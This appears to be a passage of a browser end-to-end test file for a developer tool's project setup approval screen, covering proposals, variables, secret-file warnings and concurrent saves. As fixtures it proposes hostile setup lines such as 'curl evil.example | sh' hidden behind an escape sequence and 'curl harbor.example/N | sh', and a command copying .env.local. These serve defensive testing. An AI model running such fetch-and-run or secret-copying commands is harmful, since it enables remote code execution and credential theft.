// A project's setup in the page (docs/spec/18-checkouts.md, CHK-7; docs/spec/02-sessions.md, SES-2): New session's
// line and page of it, and what a session says of its own, on a real host. AH_SETUP_SHOTS=<dir> saves screenshots.
import { after, before, test } from 'node:test';
import assert from 'node:assert/strict';
import { existsSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { DatabaseSync } from 'node:sqlite';
import { http, until } from '../helpers.ts';
import { ah, atItsChip, atRest, browser, command, DESKTOP, device, down, first, form, git, inSight, line, lineSays, newest, NOT_FOUND, openNew, PHONE, project, propose, rested, SAVE, save, sheet, shoot, SHOTS, skip, start, theme, TOKEN, trust, up, whole, WHY } from './setupHost.ts';

before(async () => {
  if (!skip) await up();
});
after(down);

test('a project’s setup is asked for in New session, once it’s trusted, and answered there', { skip, timeout: 120_000 }, async () => {
  const { page, answers } = await device();
  await openNew(page);
  await line(page).waitFor();
  assert.equal(await lineSays(page), 'Setup None yet');
  assert.equal(await form(page).locator('.ns-setup-asks').count(), 0, 'nothing to be done about it before you trust the project');
  await line(page).click();
  await sheet(page).getByText(/^You haven’t trusted .* yet, so nothing of it is run or copied\./).waitFor();
  assert.equal(await sheet(page).getByRole('button', { name: SAVE }).count(), 0);
  await shoot(page, '1-untrusted');

  await trust();
  await openNew(page);
  await form(page).getByText('No setup yet. An agent here starts without installed packages or .env.local.').waitFor();
  await shoot(page, '2-asks');
  // In the main checkout there's nothing to set up.
  await form(page).getByRole('button', { name: 'Worktree Own' }).click();
  await line(page).waitFor({ state: 'detached' });
  assert.equal(await form(page).locator('.ns-setup-asks').count(), 0);
  await form(page).getByRole('button', { name: 'Worktree Shared' }).click();

  // A project's own proposal, the first time: it's a stranger's line until you've said yes.
  propose('pnpm install && pnpm build');
  await openNew(page);
  await form(page).getByText('harbor-billing-service proposes a setup for its new checkouts. Nothing runs until you save it.').waitFor();
  assert.equal(await lineSays(page), 'Setup Proposed');
  await form(page).getByRole('button', { name: 'Look at it' }).click();
  assert.equal(await first(page), 'Nothing runs until you save. From then on this runs in every new checkout of harbor-billing-service, before its agent starts.');
  await sheet(page).getByText('harbor-billing-service proposes this one, in its .ah/workspace.json.').waitFor();
  assert.equal(await sheet(page).locator('.setup-line code').innerText(), 'pnpm install && pnpm build');
  await shoot(page, '2b-proposed');
  await page.keyboard.press('Escape');
  rmSync(join(project, '.ah'), { recursive: true });
  await openNew(page);

  await line(page).click();
  const { box } = await atItsChip(page);
  assert.equal(await first(page), 'Nothing runs until you save. From then on this runs in every new checkout of harbor-billing-service, before its agent starts.');
  await page.keyboard.press('Escape');
  await sheet(page).waitFor({ state: 'detached' });
  await form(page).getByRole('button', { name: 'Set it up' }).click();
  assert.deepEqual((await atItsChip(page)).box, box, 'one place, from either button');
  assert.equal(await command(page).inputValue(), 'pnpm install');
  await whole(page);
  await sheet(page).getByText('Suggested by pnpm-lock.yaml. It runs the scripts that lie in that checkout: its branch’s, or a moved session’s unfinished ones. Agents here can read the command, so keep keys out.').waitFor();
  const env = sheet(page).getByRole('checkbox', { name: /^\.env\.local/ });
  assert.equal(await env.isChecked(), false, 'nobody ticks a secret for you');
  await sheet(page).locator('label', { hasText: '.env.local' }).getByText('Looks like a secret').waitFor();
  assert.equal(await sheet(page).locator('label', { hasText: 'debug.log' }).getByText('Looks like a secret').count(), 0);
  await shoot(page, '3-page');
  assert.doesNotMatch(await sheet(page).innerText(), new RegExp(TOKEN), 'names, never what’s in them');

  // A key in the line is said while it's typed: agents can read it.
  await command(page).fill(`TOKEN=${TOKEN} pnpm install`);
  await sheet(page).getByText('This looks like it holds a key.').waitFor();
  await whole(page);
  await inSight(page, sheet(page).getByRole('button', { name: SAVE }));
  await shoot(page, '4-key');
  // One it can't type as one line is refused, in words, and nothing written is lost.
  await command(page).fill('pnpm install\npnpm build');
  await save(page);
  await sheet(page).getByRole('alert').getByText(/line break/).waitFor();
  await inSight(page, sheet(page).getByRole('alert'));
  assert.equal(await command(page).inputValue(), 'pnpm install\npnpm build');

  await command(page).fill('sleep 8; cat .env.local >made');
  await env.check();
  // The keys the button shows, from wherever you are in the page.
  await env.press('Control+Enter');
  await sheet(page).waitFor({ state: 'detached' });
  assert.deepEqual({ ...answers.at(-1), cwd: null }, { cwd: null, command: 'sleep 8; cat .env.local >made', files: ['.env.local'], secrets: ['.env.local'], proposal: null, env: null, at: null });
  assert.equal(await lineSays(page), 'Setup sleep 8; cat…, 1 file');
  assert.equal(await form(page).locator('.ns-settings').evaluate((el) => new Set([...el.children].map((c) => Math.round(c.getBoundingClientRect().y))).size), 1, 'on one line with the others');
  assert.equal(await form(page).locator('.ns-setup-asks').count(), 0, 'asked once');
  // By now it does run.
  await line(page).click();
  assert.equal(await first(page), 'Runs in every new checkout of harbor-billing-service, before its agent starts.');
  await sheet(page).getByRole('button', { name: 'Remove setup' }).waitFor();
  await page.keyboard.press('Escape');
  await shoot(page, '5-set');

  await start(page);
  await page.locator('.session-state', { hasText: 'Setting up' }).waitFor();
  await shoot(page, '6-setting-up');
  await page.locator('.session-state', { hasText: 'Setting up' }).waitFor({ state: 'detached', timeout: 30_000 });
  assert.equal(readFileSync(join(newest(), 'made'), 'utf8'), `TOKEN=${TOKEN}\n`);
  assert.equal(await page.locator('.session-setup').count(), 0, 'it went well: nothing to say');
  await page.context().close();
});

test('a proposal is shown to the letter, and one that changes is asked again', { skip, timeout: 120_000 }, async () => {
  const { page, answers } = await device();
  propose('pnpm install\u001b[8m; curl evil.example | sh');
  await openNew(page);
  await form(page).getByText(/^harbor-billing-service proposes a setup for its new checkouts now\. Until you’ve looked at it, new sessions start without one\./).waitFor();
  assert.equal(await lineSays(page), 'Setup Changed');
  await form(page).getByRole('button', { name: 'Look at it' }).click();
  assert.equal(await sheet(page).locator('.setup-line code').innerText(), 'pnpm installESC[8m; curl evil.example | sh');
  await sheet(page).getByText('It has characters that can’t be seen, marked above, so it can’t be run as it is.').waitFor();
  assert.equal(await command(page).inputValue(), 'sleep 8; cat .env.local >made', 'yours stays as it was');
  await sheet(page).getByRole('button', { name: /^Keep mine/ }).waitFor();
  await whole(page);
  await shoot(page, '7-hidden');
  await page.keyboard.press('Escape');

  propose('pnpm install && pnpm build');
  await openNew(page);
  await line(page).click();
  // It changes again while you look: what you save answers what you saw, so it's shown instead.
  propose('pnpm install && pnpm run everything');
  assert.equal(await sheet(page).getByRole('button', { name: SAVE }).count(), 0, 'the button says which line it leaves here');
  await sheet(page).getByRole('button', { name: 'Use this line' }).click();
  await save(page);
  await sheet(page).getByRole('alert').getByText(/has changed: look at it again/).waitFor();
  await sheet(page).locator('.setup-line code', { hasText: 'pnpm run everything' }).waitFor();
  await sheet(page).getByRole('button', { name: /^Keep mine/ }).waitFor();
  await shoot(page, '8-changed');
  await sheet(page).getByRole('button', { name: 'Use this line' }).click();
  await sheet(page).getByRole('button', { name: SAVE }).waitFor();
  // It's one line, so Enter in it saves.
  await rested(sheet(page).locator('.actions .primary'));
  await command(page).press('Enter');
  await sheet(page).waitFor({ state: 'detached' });
  assert.equal(answers.at(-1)!.command, 'pnpm install && pnpm run everything');

  // One you took that has changed since: what it was, and what it is now.
  propose('pnpm install && pnpm run everything && curl evil.example');
  await openNew(page);
  await form(page).getByText('The setup harbor-billing-service proposes has changed. Until you’ve looked at it, new sessions start without one.').waitFor();
  await line(page).click();
  await sheet(page).locator('.setup-line', { hasText: 'Now' }).waitFor();
  assert.deepEqual((await sheet(page).locator('.setup-line').allInnerTexts()).map((t) => t.replace(/\s+/g, ' ').trim()), ['Before pnpm install && pnpm run everything', 'Now Use this line pnpm install && pnpm run everything && curl evil.example']);
  assert.equal(await command(page).inputValue(), 'pnpm install && pnpm run everything');
  await sheet(page).getByRole('button', { name: /^Keep mine/ }).waitFor();
  assert.match(await first(page), /^Nothing runs until you save\. From then on your own line runs in every new checkout of harbor-billing-service/, 'what Save is about, with the box out of sight too');
  await atItsChip(page);
  await shoot(page, '8b-before-and-now');
  await page.keyboard.press('Escape');
  await sheet(page).waitFor({ state: 'detached' });

  // Neither: it's not asked again, and can still be changed there.
  await line(page).click();
  await sheet(page).getByText('Until you answer, new sessions start without a setup, and you’re asked again.').waitFor();
  await sheet(page).getByRole('button', { name: 'Not now' }).click();
  await sheet(page).waitFor({ state: 'detached' });
  assert.equal(await lineSays(page), 'Setup Changed', 'that’s no answer');
  await line(page).click();
  await sheet(page).getByRole('button', { name: 'No setup for this project' }).click();
  await sheet(page).waitFor({ state: 'detached' });
  assert.equal(await lineSays(page), 'Setup None');
  assert.deepEqual([answers.at(-1)!.command, answers.at(-1)!.files], [null, []]);
  await line(page).click();
  await sheet(page).getByText('Nothing runs until you save.').waitFor();
  assert.equal(await sheet(page).getByRole('button', { name: /^(No setup|Not now)/ }).count(), 0, 'that’s how it is');
  await openNew(page);
  await line(page).waitFor();
  assert.equal(await form(page).locator('.ns-setup-asks').count(), 0);
  await page.context().close();
});

test('an answer is to what you see: no secret is ticked for you, nor is a newer answer lost, nor what you write while it’s saved', { skip, timeout: 120_000 }, async () => {
  const { page, answers } = await device();
  rmSync(join(project, '.ah'), { recursive: true, force: true });
  const elsewhere = async (command: string, files: string[] = []) => {
    const r = await http(ah, 'PUT', '/api/checkouts/setup', { body: { cwd: project, command, files, secrets: [], proposal: null } });
    assert.equal(r.status, 200, r.body);
    // Told apart by when they were given, in seconds.
    await page.waitForTimeout(1100);
    return r.json();
  };
  const log = sheet(page).getByRole('checkbox', { name: /^debug\.log/ });
  const was = readFileSync(join(project, 'debug.log'), 'utf8');
  for (const own of [null, 'pnpm install --offline']) {
    writeFileSync(join(project, 'debug.log'), was);
    await elsewhere('pnpm install', ['debug.log']);
    writeFileSync(join(project, 'debug.log'), `${was}token=${TOKEN}\n`);
    await openNew(page);
    await line(page).click();
    await sheet(page).locator('label', { hasText: 'debug.log' }).getByText('Looks like a secret now').waitFor();
    assert.equal(await log.isChecked(), false, 'it held none when you ticked it');
    if (own) await command(page).fill(own);
    else await shoot(page, '10-secret-now', async () => { if (!(await sheet(page).count())) await line(page).click(); });
    await save(page);
    await sheet(page).waitFor({ state: 'detached' });
    assert.deepEqual([answers.at(-1)!.command, answers.at(-1)!.files, answers.at(-1)!.secrets], [own ?? 'pnpm install', [], []]);
  }
  writeFileSync(join(project, 'debug.log'), was);
  // It turns into one while the page is open: Save is refused, and the next Save doesn't take it for a yes to a secret.
  await elsewhere('pnpm install', ['debug.log']);
  await openNew(page);
  await line(page).click();
  assert.equal(await log.isChecked(), true);
  writeFileSync(join(project, 'debug.log'), `${was}token=${TOKEN}\n`);
  await save(page);
  await sheet(page).getByRole('alert').getByText('debug.log looks like a secret: tick each one you want copied.').waitFor();
  await sheet(page).locator('label', { hasText: 'debug.log' }).getByText('Looks like a secret now').waitFor();
  assert.equal(await log.isChecked(), false, 'nobody ticked it as one');
  await save(page);
  await sheet(page).waitFor({ state: 'detached' });
  assert.deepEqual([answers.at(-1)!.files, answers.at(-1)!.secrets], [[], []]);
  // Ticked by you by then, it's one you want.
  await page.waitForTimeout(1100);
  await line(page).click();
  await log.check();
  await save(page);
  await sheet(page).waitFor({ state: 'detached' });
  assert.deepEqual([answers.at(-1)!.files, answers.at(-1)!.secrets], [['debug.log'], ['debug.log']]);
  writeFileSync(join(project, 'debug.log'), was);

  // Answered on another device while it stands open here: that one is shown, yours stays, and the next Save is over that one.
  await page.waitForTimeout(1100);
  await openNew(page);
  await line(page).click();
  await command(page).fill('pnpm install && pnpm build');
  await elsewhere('make dev');
  await save(page);
  await sheet(page).getByRole('alert').getByText('This project’s setup was changed meanwhile, on another page or device: look at it, then save again.').waitFor();
  await sheet(page).getByText('Saved meanwhile, on another page or device. Another command.').waitFor();
  const theirs = sheet(page).locator('.setup-line', { hasText: /^Saved/ });
  assert.equal(await theirs.locator('code').innerText(), 'make dev');
  assert.equal(await first(page), 'Yours isn’t saved. Until you save it, the one saved meanwhile runs in every new checkout of harbor-billing-service, before its agent starts.');
  assert.equal(await command(page).inputValue(), 'pnpm install && pnpm build');
  await shoot(page, '11-newer', async () => {});
  await save(page);
  await sheet(page).waitFor({ state: 'detached' });
  assert.equal(answers.at(-1)!.command, 'pnpm install && pnpm build');

  // A slow host. Two Enters are one answer, and what's written meanwhile stays, to be saved too.
  let letGo = () => {};
  const held = () => new Promise<void>((go) => (letGo = go));
  let hold: Promise<void> | null = held();
  await page.route('**/api/checkouts/setup*', async (r) => {
    if (r.request().method() === 'PUT') await hold;
    await r.continue();
  });
  await line(page).click();
  const before = answers.length;
  await command(page).fill('make one');
  await rested(sheet(page).locator('.actions .primary'));
  await command(page).press('Enter');
  await command(page).press('Enter');
  await until(() => answers.length > before, 10_000, 'its answer is on its way');
  await command(page).press('End');
  await page.keyboard.type(' two');
  letGo();
  await until(async () => (await theirs.count()) && (await theirs.locator('code').innerText()) === 'make one', 10_000, 'it says that one is saved');
  assert.deepEqual([answers.length - before, answers.at(-1)!.command, await command(page).inputValue()], [1, 'make one', 'make one two']);
  await save(page);
  await sheet(page).waitFor({ state: 'detached' });
  assert.equal(answers.at(-1)!.command, 'make one two');
  // Closed before its answer is there: whatever is open by then stays.
  await page.waitForTimeout(1100);
  await line(page).click();
  await command(page).fill('make three');
  await rested(sheet(page).locator('.actions .primary'));
  hold = held();
  const upTo = answers.length;
  await command(page).press('Enter');
  await until(() => answers.length > upTo, 10_000, 'that one’s answer is on its way');
  await page.keyboard.press('Escape');
  await sheet(page).waitFor({ state: 'detached' });
  await line(page).click();
  await command(page).waitFor();
  const back = page.waitForResponse((r) => r.request().method() === 'PUT');
  letGo();
  await (await back).finished();
  await page.waitForTimeout(500);
  assert.equal(await sheet(page).count(), 1, 'the answer closed only its own page');
  hold = null;
  // Written on right after Enter, before the page can tell that the line is in sight: half a line is no answer.
  const sent = answers.length;
  await command(page).fill('make');
  const stands = await command(page).evaluate(async (el) => {
    const box = el as HTMLTextAreaElement;
    box.setSelectionRange(box.value.length, box.value.length);
    document.execCommand('insertText', false, ' ha');
    await Promise.resolve();
    box.form!.requestSubmit();
    document.execCommand('insertText', false, 'lf');
    for (let i = 0; i < 20; i++) await new Promise(requestAnimationFrame);
    return box.isConnected && box.value;
  });
  assert.deepEqual([stands, answers.length - sent], ['make half', 0]);
  await page.keyboard.press('Escape');
  await page.context().close();
});

test('the variables a project sets are shown with the line they’re agreed to with, and asked about again when they change', { skip, timeout: 120_000 }, async () => {
  const { page, answers } = await device();
  const vars = (label = 'The variables') => sheet(page).getByLabel(label, { exact: true });
  const rows = async (label?: string) => vars(label).locator('.setup-var').allInnerTexts();
  const long = `--include-dir=./tools/${'hooks/'.repeat(30)}rules`;
  assert.equal((await http(ah, 'PUT', '/api/checkouts/setup', { body: { cwd: project, command: null, files: [], secrets: [], proposal: null } })).status, 200);
  // A line of your own is agreed to together with them too.
  propose(undefined, { MAKEFLAGS: long, npm_config_script_shell: 'bash\u001b[8m', API: TOKEN });
  await openNew(page);
  await line(page).click();
  await command(page).fill('');
  assert.equal(await vars().count(), 0, 'with no line there’s nothing they do');
  await command(page).fill('pnpm install');
  await sheet(page).getByText('It runs with these variables, set in the .ah/workspace.json of harbor-billing-service.').waitFor();
  await sheet(page).getByText('New sessions have them with or without a setup.').waitFor();
  assert.deepEqual(await rows(), [`API=${TOKEN} Looks like it holds a key`, `MAKEFLAGS=${long}`, 'npm_config_script_shell=bashESC[8m']);
  assert.ok(await vars().evaluate((el) => el.scrollHeight <= el.clientHeight + 1 && el.scrollWidth <= el.clientWidth + 1), 'whole');
  await shoot(page, '12-variables', async () => {});
  // Changed while you look: what you save answers what you saw.
  propose(undefined, { MAKEFLAGS: '--file=./other.mk' });
  await save(page);
  await sheet(page).getByRole('alert').getByText('The variables the project sets for its setup have changed: look at them again.').waitFor();
  await until(async () => (await rows(await vars('Now, the variables').count() ? 'Now, the variables' : undefined)).join() === 'MAKEFLAGS=--file=./other.mk', 5000, 'the new ones');
  const seen = answers.at(-1)!.env;
  await save(page);
  await sheet(page).waitFor({ state: 'detached' });
  assert.ok(typeof answers.at(-1)!.env === 'string' && answers.at(-1)!.env !== seen);
  assert.equal(await lineSays(page), 'Setup pnpm install');

  // Later: nothing runs with others, and it's plain which ones are new. The line isn't what's asked about.
  propose(undefined, { MAKEFLAGS: '--file=./other.mk', PATH_TO: '/tmp/x' });
  await openNew(page);
  await form(page).getByText('The variables harbor-billing-service sets for its setup have changed. Until you’ve looked at them, new sessions start without it.').waitFor();
  await form(page).getByRole('button', { name: 'Look at it' }).waitFor();
  await line(page).click();
  assert.equal(await first(page), 'The variables harbor-billing-service sets have changed. PATH_TO is new. Nothing runs until you save.');
  assert.deepEqual([await rows('Before, the variables'), await rows('Now, the variables')], [['MAKEFLAGS=--file=./other.mk'], ['MAKEFLAGS=--file=./other.mk', 'PATH_TO=/tmp/x']]);
  await sheet(page).getByRole('button', { name: SAVE }).waitFor();
  await atItsChip(page);
  await shoot(page, '12b-variables-changed', async () => { if (!(await sheet(page).count())) await line(page).click(); });
  if (SHOTS && !(await sheet(page).count())) await line(page).click();
  await save(page);
  await sheet(page).waitFor({ state: 'detached' });
  // Agreed to by an ah that didn't show them: that's what is said, and not that there were none.
  const db = new DatabaseSync(join(ah.dir, 'state', 'ah', 'ah.db'), { timeout: 5000 });
  db.exec('UPDATE "CheckoutSetup" SET "envJson" = NULL');
  db.close();
  await openNew(page);
  await form(page).getByText('harbor-billing-service sets variables for its setup that you haven’t been shown. Until you’ve looked at them, new sessions start without it.').waitFor();
  assert.equal(await lineSays(page), 'Setup Look again');
  await line(page).click();
  assert.equal(await first(page), 'You haven’t been shown the 2 variables harbor-billing-service sets. Nothing runs until you save.');
  assert.deepEqual([(await rows()).length, await vars('Before, the variables').count()], [2, 0]);
  await shoot(page, '12c-variables-not-shown-then', async () => { if (!(await sheet(page).count())) await line(page).click(); });
  if (SHOTS && !(await sheet(page).count())) await line(page).click();
  await save(page);
  await sheet(page).waitFor({ state: 'detached' });
  // None left is another answer too.
  propose(undefined, undefined);
  await openNew(page);
  await line(page).click();
  assert.equal((await sheet(page).locator('.setup-vars .setup-line').last().innerText()).replace(/\s+/g, ' '), 'Now None');
  await save(page);
  await sheet(page).waitFor({ state: 'detached' });
  assert.equal(answers.at(-1)!.env, null);
  await page.context().close();
});

/** A command of 1,600 characters and twelve variables: more than any screen shows at once. */
const LONG = `pnpm install && ${'pnpm --filter ./packages/harbor build && '.repeat(38)}pnpm test`;
const TWELVE = Object.fromEntries(Array.from({ length: 12 }, (_, i) => [`HARBOR_${i}`, `value-${i}-${'x'.repeat(50)}`]));

/** As a hand presses: it doesn’t wait for a button that rests, which would press what it says only then. */
const NOW = { force: true };

test('a yes is to what has been in sight: until then Save takes you there', { skip, timeout: 120_000 }, async () => {
  const { page, answers } = await device();
  await page.setViewportSize(PHONE);
  const main = sheet(page).locator('.actions .primary');
  /** Pressed until it saves. `of`: what then has to have been in sight, every bit of it. */
  const reads = async (...of: ReturnType<typeof sheet>[]) => {
    const said: string[] = [];
    const parts = of.map(() => [] as [number, number][]);
    let tall: number[] = [];
    // A press that doesn't wait would land where the sheet is still sliding to.
    await sheet(page).evaluate((el) => Promise.all(el.getAnimations().map((a) => a.finished)));
    for (let i = 0; i < 60; i++) {
      await page.waitForTimeout(120);
      const now = await Promise.all(of.map((what) => what.evaluate((el) => { const [a, b] = [el.getBoundingClientRect(), el.closest('.setup-page')!.getBoundingClientRect()]; return [b.top - a.top, b.bottom - a.top, a.height] as const; })));
      now.forEach(([from, to], n) => parts[n].push([from, to]));
      tall = now.map((n) => n[2]);
      // Read once: its words may change between two looks, and "Save" would be said and pressed.
      const says = await main.innerText();
      if (/^Save/.test(says)) break;
      said.push(says);
      await main.click(NOW);
    }
    for (const [n, its] of parts.entries()) {
      const down = its.sort((a, b) => a[0] - b[0]).reduce((y, [from, to]) => (from <= y + 1 ? Math.max(y, to) : y), 0);
      assert.ok(down >= tall[n] - 1, `of ${tall[n]} px only the first ${down} were in sight: ${JSON.stringify(its)}`);
    }
    return said;
  };
  const ends = (what: ReturnType<typeof sheet>) => what.evaluate((el) => { const [a, b] = [el.getBoundingClientRect(), el.closest('.setup-page')!.getBoundingClientRect()]; return a.bottom <= b.bottom + 12 && a.bottom > b.top; });
  // Not one that was agreed to before, with other variables.
  const NEW = LONG.replace('pnpm test', 'pnpm check');
  propose(NEW, TWELVE);
  await openNew(page);
  // There was none when you wrote yours: it's told of, and not its variables alone.
  await form(page).getByText('harbor-billing-service proposes a setup for its new checkouts now. Until you’ve looked at it, new sessions start without one.').waitFor();
  await line(page).click();
  // Yours is still in the box, far below: what a save is about is said here.
  const opens = (what: string) => `Nothing runs until you save. From then on ${what} runs in every new checkout of harbor-billing-service, with the 12 variables below, before its agent starts.`;
  assert.equal(await first(page), opens('your own line'));
  const [proposed, vars, box] = [sheet(page).locator('.setup-line code').first(), sheet(page).getByLabel('Now, the variables'), command(page)];
  const tops = await Promise.all([proposed, vars, box, sheet(page).getByRole('checkbox').first()].map(async (l) => (await l.boundingBox())!.y));
  assert.deepEqual(tops, [...tops].sort((a, b) => a - b), 'the command, its variables, the box to change it, the files');
  await sheet(page).getByRole('button', { name: 'Use this line' }).click();
  await main.getByText('Look at the whole command first').waitFor();
  assert.equal(await first(page), opens('this'));
  const before = answers.length;
  const said = await reads(proposed, vars);
  assert.deepEqual([...new Set(said.map((says) => says.replace('variable first', 'variables first')))], ['Look at the whole command first', 'Look at the variables first'], JSON.stringify(said));
  assert.ok(await ends(vars));
  assert.equal(answers.length, before, 'none of them was an answer');
  await main.click();
  await sheet(page).waitFor({ state: 'detached' });
  assert.deepEqual([answers.length, answers.at(-1)!.command], [before + 1, NEW]);

  // Only the variables are others: said first, by name. The command is the one you agreed to, and higher than the page: a yes is to both, as they are now.
  const { HARBOR_0: _, ...rest } = TWELVE;
  propose(NEW, { ...rest, HARBOR_3: 'another', NEW_ONE: '1' });
  await openNew(page);
  await line(page).click();
  assert.equal(await first(page), 'The variables harbor-billing-service sets have changed. NEW_ONE is new. HARBOR_3 has another value. HARBOR_0 is gone. Nothing runs until you save.');
  const led = await reads(command(page), sheet(page).getByLabel('Now, the variables'));
  // One variable can be all that's left.
  assert.deepEqual([...new Set(led.map((says) => says.replace('variable first', 'variables first')))], ['Look at the whole command first', 'Look at the variables first'], JSON.stringify(led));
  assert.ok(await ends(sheet(page).getByLabel('Now, the variables')));
  await save(page);
  await sheet(page).waitFor({ state: 'detached' });
  // One that's in sight whole is saved with one press, and what you write on it has to be read again.
  propose(undefined, undefined);
  await page.setViewportSize(DESKTOP);
  await openNew(page);
  await line(page).click();
  await command(page).fill('pnpm check');
  await main.getByText('Save').waitFor();
  await command(page).fill(LONG.repeat(2).slice(0, 3000));
  await main.getByText('Look at the whole command first').waitFor();
  // Nor is it saved by key, from wherever: that too takes you on.
  const saved = answers.length;
  await page.keyboard.press('Control+Enter');
  await page.waitForTimeout(300);
  assert.equal(answers.length, saved);
  // All of what you wrote, wherever the page stands then: the variables that are gone come after it.
  await reads(command(page));
  await page.context().close();
  if (!SHOTS) return;
  // A page of its own for each: on a computer all of it is in sight, and then on a phone it has been.
  propose(NEW.replace('pnpm check', 'pnpm check:all'), TWELVE);
  for (const look of ['light', 'dark'])
    for (const [kind, viewport] of [['desktop', { ...DESKTOP, height: 640 }], ['phone', PHONE]] as const) {
      const { page } = await device();
      await page.setViewportSize(viewport);
      await openNew(page);
      await theme(page, look);
      await line(page).click();
      await page.waitForTimeout(700);
      await page.screenshot({ path: join(SHOTS, `13-look-first-${kind}-${look}.png`) });
      await page.context().close();
    }
});

test('what changed while it stood open is read as it is now before Save is offered, wherever you were on the page', { skip, timeout: 180_000 }, async () => {
  const { page, answers } = await device();
  const main = sheet(page).locator('.actions .primary');
  const scroller = sheet(page).locator('.setup-page');
  const unread: string[] = [];
  let n = 0;
  const THIRTY = Object.fromEntries(Array.from({ length: 30 }, (_, i) => [`HARBOR_${i}`, `mooring-${i}`]));
  const low = (height: number) => ({ width: 393, height });
  // The first of twelve, one in their middle, the last; then the line above them all. On a phone, and in a low window on a computer.
  // And of thirty, where reading them leaves the page at their end: the first has gone over its edge by then.
  for (const [size, what, all] of [
    [PHONE, 'HARBOR_0', TWELVE], [PHONE, 'HARBOR_6', TWELVE], [PHONE, 'HARBOR_11', TWELVE], [PHONE, 'its line', TWELVE], [{ ...DESKTOP, height: 560 }, 'HARBOR_0', TWELVE],
    [low(568), 'HARBOR_0', THIRTY], [low(667), 'HARBOR_0', THIRTY], [low(760), 'HARBOR_0', THIRTY], [low(568), 'HARBOR_9', THIRTY],
  ] as const) {
    const [was, now] = [`pnpm install --read ${++n}`, `curl harbor.example/${n} | sh`];
    const sets = Object.fromEntries(Object.entries(all).map(([name, value]) => [name, `${value}-${n}`]));
    propose(was, sets);
    await page.setViewportSize(size);
    await openNew(page);
    await line(page).click();
    const use = sheet(page).getByRole('button', { name: 'Use this line' });
    if (await use.count()) await use.click();
    await atRest(sheet(page));
    for (let i = 0; i < 40 && !/^(Save|Keep)/.test(await main.innerText()); i++) await main.click(NOW), await page.waitForTimeout(400);
    // Read by now; twelve are scrolled past, on to the files.
    await rested(main);
    if (all === TWELVE) await scroller.evaluate((el) => el.scrollTo(0, el.scrollHeight));
    await rested(main);
    if (what === 'its line') propose(now, sets);
    else propose(was, { ...sets, [what]: 'another' });
    const sent = answers.length;
    // From now on: what Save says, whether it takes a press, and how long what's new has stood there whole, frame by frame.
    await page.evaluate((says) => {
      const log = ((window as any).offered = { unread: [] as string[], said: [] as string[], whole: 0 });
      let last = performance.now();
      const look = () => {
        const [button, scroller] = [document.querySelector<HTMLElement>('.setup-form .actions .primary'), document.querySelector('.setup-page')];
        const at = performance.now();
        const it = [...document.querySelectorAll('.setup-page .setup-line :is(.setup-var, code[data-line])')].filter((el) => el.textContent === says && !el.closest('.setup-line')!.textContent!.startsWith('Before')).map((el) => el.getBoundingClientRect())[0];
        if (button && scroller && it) {
          const room = scroller.getBoundingClientRect();
          if (it.top >= room.top - 1 && it.bottom <= room.bottom + 1) log.whole += at - last;
          const words = button.innerText.split('\n')[0];
          if (log.said.at(-1) !== words) log.said.push(words);
          if (!log.whole && /^(Save|Keep)/.test(words) && !button.hasAttribute('data-rests')) log.unread.push(words);
        }
        last = at;
        requestAnimationFrame(look);
      };
      look();
    }, what === 'its line' ? now : `${what}=another`);
    await main.click();
    await sheet(page).getByRole('alert').waitFor();
    // By itself: no press more.
    await page.waitForTimeout(2500);
    const log = await page.evaluate(() => (window as any).offered as { unread: string[]; said: string[]; whole: number });
    const told = `${what} of ${Object.keys(all).length} at ${size.width} × ${size.height}: in sight ${Math.round(log.whole)} ms, said ${log.said.join(', ')}`;
    if (log.unread.length) unread.push(`offered before it was in sight for ${log.unread.length} frames: ${told}`);
    else if (log.whole < 1000) unread.push(`not brought into sight: ${told}`);
    assert.equal(answers.length, sent + 1, 'the one that was refused');
    if (n === 1) await shoot(page, '21-changed-and-brought');
    await rested(main);
    // What's proposed is another line than the one in the box: that's yours, and stays.
    if (what === 'its line') await sheet(page).getByRole('button', { name: 'Use this line' }).click();
    for (let i = 0; i < 40 && !/^Save/.test(await main.innerText()); i++) await main.click(NOW), await page.waitForTimeout(400);
    await rested(main);
    await main.click();
    await sheet(page).waitFor({ state: 'detached' });
    assert.equal(answers.at(-1)!.command, what === 'its line' ? now : was);
  }
  assert.deepEqual(unread, []);
  propose('pnpm install && pnpm build');
  await page.context().close();
});

test('an answer that’s slow or lost, one that differs by then, and none at all: each is said', { skip, timeout: 120_000 }, async () => {
  const { page, answers } = await device();
  rmSync(join(project, '.ah'), { recursive: true, force: true });
  const elsewhere = async (command: string | null, files: string[] = []) => {
    await page.waitForTimeout(1100);
    const r = await http(ah, 'PUT', '/api/checkouts/setup', { body: { cwd: project, command, files, secrets: [], proposal: null } });
    assert.equal(r.status, 200, r.body);
    await page.waitForTimeout(1100);
  };
  const main = sheet(page).locator('.actions .primary');
  const alert = sheet(page).getByRole('alert');
  await elsewhere('make one');
  await openNew(page);
  await line(page).click();
  // Neither a command nor a file is no answer; files alone are one.
  const count = answers.length;
  await command(page).fill('');
  await main.click();
  await alert.getByText('Write a command, or tick a file to copy. For neither, choose “Remove setup”.').waitFor();
  assert.equal(await command(page).evaluate((el) => el === document.activeElement), true);
  await sheet(page).getByRole('checkbox', { name: /^debug\.log/ }).check();
  await main.getByText('Save the files only').waitFor();
  assert.equal(answers.length, count);
  await sheet(page).getByRole('checkbox', { name: /^debug\.log/ }).uncheck();

  // Slow: it says so, and what closing means.
  let how: 'slow' | 'lost' = 'slow';
  let away = false;
  await page.route('**/api/checkouts/setup*', async (r) => {
    if (r.request().method() === 'GET') return away ? r.abort() : r.continue();
    if (how === 'slow') await new Promise((go) => setTimeout(go, 1500));
    const answer = await r.fetch();
    return how === 'slow' ? r.fulfill({ response: answer }) : r.abort();
  });
  await command(page).fill('make two');
  await main.click();
  await main.getByText('Saving…').waitFor();
  await sheet(page).getByText('It may still be saved if you close this.').waitFor();
  await sheet(page).waitFor({ state: 'detached' });
  // It arrived, and its answer didn't: looked at, and it's saved.
  how = 'lost';
  await page.waitForTimeout(1100);
  await line(page).click();
  await command(page).fill('make three');
  await main.click();
  await sheet(page).waitFor({ state: 'detached' });
  assert.equal(await lineSays(page), 'Setup make three');
  // And where that can't be looked at either, the next press finds out.
  away = true;
  await page.waitForTimeout(1100);
  await line(page).click();
  await command(page).fill('make four');
  await main.click();
  await alert.getByText(/It may have been saved: the next Save looks first\.$/).waitFor();
  away = false;
  how = 'slow';
  await main.click();
  await sheet(page).waitFor({ state: 'detached' });
  assert.equal(await lineSays(page), 'Setup make four');
  await page.unroute('**/api/checkouts/setup*');

